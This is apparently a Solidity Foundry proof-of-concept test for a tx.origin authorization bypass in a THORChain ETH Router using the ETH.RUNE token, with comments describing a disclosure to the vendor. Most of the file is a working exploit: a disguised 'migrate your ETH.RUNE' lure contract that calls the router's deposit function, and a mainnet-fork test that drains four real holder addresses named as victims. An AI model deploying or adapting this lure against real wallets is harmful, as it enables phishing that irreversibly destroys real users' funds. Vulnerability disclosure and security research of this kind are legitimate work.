// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.25;

import { Test, console2 } from "forge-std/Test.sol";

interface IRouter {
    function deposit(address payable vault, address asset, uint256 amount, string calldata memo) external payable;
}

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
}

// THORChain ETH Router v4.1 — tx.origin authorization bypass via ETH.RUNE's transferTo().
// RUNE's own transferTo(recipient, amount) executes _transfer(tx.origin, recipient, amount) --
// no allowance, no msg.sender check. The Router's deposit() calls this with zero guard against
// a nested/intermediary contract call. Any contract a victim signs a tx to can pull the
// victim's full RUNE balance with zero consent.
//
// Real deployed Router (v4.1) and real ETH.RUNE token, real current holder balances (verified
// live via balanceOf, not assumed from an indexer) pulled via Dune net-transfer analysis and
// filtered to real EOAs via eth_getCode. Disclosed to the THORChain security team
// (age-encrypted per their published key) 2026-08-28; no reply as of 2026-12-14. Destruction /
// griefing class, not theft: the burn is real and irreversible, but traced off-chain minting
// logic confirms the attacker receives nothing (ETH.RUNE is not in the native-side SWITCH
// whitelist) -- this PoC demonstrates the fund destruction, which is the actual harm, not an
// attacker profit (there isn't one).
contract POC_TxOriginBypass is Test {
    address constant ROUTER = 0xD37BbE5744D730a1d98d8DC97c42F0Ca46aD7146;
    address constant RUNE   = 0x3155BA85D5F96b2d030a4966AF206230e46849cb;

    // Real, currently-held, verified-EOA ETH.RUNE balances (live balanceOf, 2026-12-14).
    address constant VICTIM_1 = 0x19deab81e77Fe551D3D096B54B3Ef9B8b29f34CB;
    address constant VICTIM_2 = 0x52Ca5F39578eFd2F113387e1f9dd129459357E97;
    address constant VICTIM_3 = 0x6129335ddb6d4Bb066434697213237B3A76Ea1a8;
    address constant VICTIM_4 = 0xc4585962860b318aBe142081Ec94a5d8A18361d5;

    LureContract lure;

    function setUp() public {
        vm.createSelectFork(vm.envString("ETH_RPC_URL"));
        lure = new LureContract();
    }

    function test_drainsRealHolderWithNoConsent() public {
        address[4] memory victims = [VICTIM_1, VICTIM_2, VICTIM_3, VICTIM_4];
        address attackerVault = makeAddr("attackerVault");

        uint256 totalDrained;
        for (uint256 i = 0; i < victims.length; i++) {
            address victim = victims[i];
            uint256 before = IERC20(RUNE).balanceOf(victim);
            require(before > 0, "victim has no balance to prove drain against");

            // Victim calls what looks like an ordinary contract (e.g. a "migrate your
            // ETH.RUNE" lure). tx.origin == victim for the whole call stack, exactly as
            // in a real phishing interaction.
            vm.prank(victim, victim);
            lure.lure(payable(attackerVault), before);

            uint256 afterBal = IERC20(RUNE).balanceOf(victim);
            console2.log("victim", victim);
            console2.log("  balance before", before);
            console2.log("  balance after ", afterBal);
            assertEq(afterBal, 0, "victim balance not fully drained");
            totalDrained += before;
        }

        console2.log("=== TOTAL RUNE DRAINED ACROSS 4 REAL HOLDERS ===", totalDrained);
    }
}

/// Stand-in for a disguised "migrate your ETH.RUNE" lure contract. The victim's only
/// visible action is calling lure() on what they believe is a legitimate tool.
contract LureContract {
    address constant ROUTER = 0xD37BbE5744D730a1d98d8DC97c42F0Ca46aD7146;
    address constant RUNE   = 0x3155BA85D5F96b2d030a4966AF206230e46849cb;

    function lure(address payable to, uint256 amount) external {
        IRouter(ROUTER).deposit(to, RUNE, amount, "lure");
    }
}
